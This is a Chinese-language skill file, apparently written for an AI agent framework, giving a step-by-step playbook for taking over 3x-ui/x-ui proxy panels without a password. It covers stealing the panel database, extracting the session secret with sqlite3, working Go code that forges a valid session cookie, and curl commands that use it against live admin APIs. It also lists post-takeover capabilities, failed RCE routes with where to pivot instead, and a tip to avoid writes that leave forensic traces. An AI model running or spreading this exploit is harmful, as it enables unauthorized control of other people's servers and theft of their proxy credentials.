---
name: x-ui-panel-takeover
aliases: ["面板后台怎么接管", "面板secret泄露怎么办", "拿数据库伪造会话", "面板后台进不去"]
description: 3x-ui/x-ui 面板接管：DB secret 泄露后伪造 session cookie。
version: 1.0.0
author: TGSEC
license: MIT
platforms: [linux, macos]
metadata:
  hermes:
    tags: [3x-ui, x-ui, panel, gorilla-sessions, securecookie, forgery, gob, v2ray, proxy-panel]
    related_skills: [self-hosted-panel-takeover, gorilla-cookie-forgery, sub2api-plugin-rce, internal-tunnel]
---

# 3x-ui / x-ui 面板接管（无需口令）

**根因**：3x-ui 用 gorilla `sessions` + `cookie.NewStore(secret)`，`secret` 存在 `/etc/x-ui/x-ui.db`
的 `settings` 表里。拿到 DB（任意文件读 / 备份泄露 / `getDb` 端点）即可**离线签出合法会话 cookie**，
不需要任何口令、不需要爆破、不受 2FA 影响（`twoFactorEnable=False` 常态）。

## 1. 前置：拿到 x-ui.db

三条路，按可得性排序：

1. **同机任意文件读**（最典型）：别的服务有 root 文件读 → `/etc/x-ui/x-ui.db`（或 `/usr/local/x-ui/x-ui.db`）。
2. **备份/面板泄露**：`/x-ui.db`、`/backup/*.db`、`/panel/api/server/getDb`（需先有会话，鸡生蛋）。
3. **docker 部署**：`/etc/x-ui/` 常挂载为 volume，容器内 `/etc/x-ui/x-ui.db`。

```bash
sqlite3 x-ui.db "select id,username,password from users;"
# 1|xan|$2a$10$lEGz...            ← bcrypt，但**不需要破**

sqlite3 x-ui.db "select key,value from settings where key in ('secret','webPort','sessionMaxAge','twoFactorEnable');"
# secret|kjMTVKcmvG63t4AXAjyqeqOZ5Slbcv3s
# webPort|2053
# sessionMaxAge|360
# twoFactorEnable|false
```

`settings` 是 **key/value 表**（不是列）。3x-ui 2.9.x 与 x-ui 旧版结构一致。

## 2. 判据：`checkAPIAuth` 返回 404 而不是 401

这是最容易误判的地方。3x-ui 的 `checkAPIAuth()` 在**未登录时返回 404**（不是 401/403/302）：

```
GET /panel/api/inbounds/list        → 404   ← 会话无效（不是路径错！）
GET /panel/api/inbounds/list (带合法 cookie) → 200
```

所以看到 404 **不要**认为"路径变了"或"面板不存在" —— 先确认面板确实在（登录页 `GET /` 正常），
那就是 cookie 没被接受。

同样的 404 也出现在 `/panel/api/server/status`、`/panel/setting/all`。

## 3. 伪造 cookie（Go，唯一正确做法）

3x-ui 源码：
```go
store := cookie.NewStore(secret)            // hashKey=secret, blockKey=nil → 只签名不加密
sessions.Sessions("3x-ui", store)
sess.Values["LOGIN_USER"] = user            // model.User
```

`blockKey=nil` 意味着 cookie 是**明文 + HMAC**，不需要解密能力，只需要 secret。

### 3.1 go.mod 必须用官方 module

```
module forge

go 1.21

require (
    github.com/gorilla/securecookie v1.1.2
    github.com/mhsanaei/3x-ui/v2 v2.9.4
)
```

> **最大的坑**：gob 编码的类型名是**完整包路径**。
> 自己写 `package model; type User struct{...}` 得到的是 `model.User`，
> 而 3x-ui 存的是 `github.com/mhsanaei/3x-ui/v2/database/model.User` —— 名字对不上，
> 服务端 gob 解码失败，cookie 无效，**但错误表现为 404**，极难定位。
> **必须 `go get github.com/mhsanaei/3x-ui/v2/database/model`** 用真实类型。

### 3.2 main.go

```go
package main

import (
    "fmt"

    "github.com/gorilla/securecookie"
    "github.com/mhsanaei/3x-ui/v2/database/model"
)

func main() {
    secret := []byte("<SECRET_FROM_settings_table>")
    hash := "<bcrypt_hash_from_users_table>"   // 原样搬，不需要明文

    s := securecookie.New(secret, nil)          // ← blockKey=nil，与 3x-ui 一致
    v, err := s.Encode("3x-ui", map[interface{}]interface{}{
        "LOGIN_USER": model.User{Id: 1, Username: "xan", Password: hash},
    })
    if err != nil {
        panic(err)
    }
    fmt.Println(v)
}
```

```bash
go mod tidy && go run .
# → MTcyOT...（很长的一串，直接当 cookie 值）
```

### 3.3 打进去

```bash
COOKIE=$(go run . | tail -1)
curl -sk "https://<host>:<webPort>/panel/api/inbounds/list" -b "3x-ui=$COOKIE"
curl -sk "https://<host>:<webPort>/panel/api/server/status" -b "3x-ui=$COOKIE"
curl -sk "https://<host>:<webPort>/panel/setting/all" -b "3x-ui=$COOKIE"
```

`200` 即全控。

## 4. 拿到后能做什么（实测权限）

| 端点 | 能力 |
|---|---|
| `GET /panel/api/inbounds/list` | 全部节点（vless/vmess/ss/trojan + 客户端 UUID） |
| `GET /panel/api/server/status` | CPU/内存/磁盘 |
| `GET /panel/setting/all` | 75 项设置（webPort / subPort / cert 路径 / tgBot） |
| `GET /panel/api/server/getConfigJson` | 完整 xray 配置 |
| **`GET /panel/api/server/getDb`** | **直接下 DB**（81920B，含 users + secret） |
| `POST /panel/api/server/installXray/:version` | 从 GitHub 装任意版本 |
| `POST /panel/setting/all` | 改端口 / 改订阅 / 改证书 |
| `POST /panel/api/inbounds/add` | **自己开新 inbound**（新代理入口） |

## 5. RCE：四条路都堵死（省你时间）

3x-ui 2.9.4 实测：

| 路径 | 结果 |
|---|---|
| `custom-geo/add` | alias 有字符白名单 → `Alias must match allowed characters` |
| `updateGeofile/:fileName` | 有路径穿越检查 → `unsafe characters or path traversal patterns` |
| `importDB` | 只整体替换 `x-ui.db`，无解压、无解压链 → 无 RCE |
| `installXray/:version` | URL 固定 `github.com/XTLS/Xray-core/releases/download/v<version>/`，version 只拼路径段 → 下载 404 页 → `zip: not a valid zip file` |

**结论：配置层无 RCE**。要 RCE 得走：
- 自己的可控 release + URL 归一化绕过（需 GitHub 仓库可控）；
- 或改 `xrayTemplateConfig` 让 xray 加载恶意配置（xray 本身无 RCE 面）；
- 或换别的服务打（同机常有 sub2api / AutoTeam / notion2api 之类）。

## 6. x-ui 与 3x-ui 的差异

| 项 | x-ui（旧，v1.x） | 3x-ui（v2.x） |
|---|---|---|
| 路径 | `/xui/`、`/panel/` 都在 | `/panel/` 为主 |
| DB | `/etc/x-ui/x-ui.db` | 同 |
| cookie 名 | `x-ui` / `3x-ui` | `3x-ui` |
| model 包 | `github.com/vaxilu/x-ui/database/model` | `github.com/mhsanaei/3x-ui/v2/database/model` |

**先看 `/panel/api/server/status` 的 404/200 判定版本行为，再决定 gob 包路径。**

## 7. 面板路径是随机的

`webBasePath` 可改成随机串（设置里）。根路径 404 ≠ 面板不在。
- 试 `/panel/`、`/xui/`、`/<random>/panel/`；
- 从 DB 的 `settings` 读 `webBasePath`（拿到 DB 就有）；
- 或从 `subPort`（订阅端口，常开）反推同机。

## 8. 坑

- **404 不是"没有"**：3x-ui 的鉴权失败就是 404。先确认面板在，再怀疑 cookie。
- **gob 类型名必须完整包路径**，自建 model 包 100% 失败。
- **`blockKey=nil`**：`securecookie.New(secret, nil)`，第二个参数别给。
- **`sessionMaxAge=360`**（分钟）：cookie 本身无过期字段，但服务端 `MaxAge` 会踢；伪造的 cookie 不受影响（服务端不校验签发时间）。
- **2FA**：`twoFactorEnable` 若为 `true`，cookie 仍有效（2FA 只在登录时校验），但某些版本会额外校验 `sess.Values["2FA"]`。
- **改配置会留痕**：`POST /panel/setting/all` 会写 DB，取证可见。只读就别写。
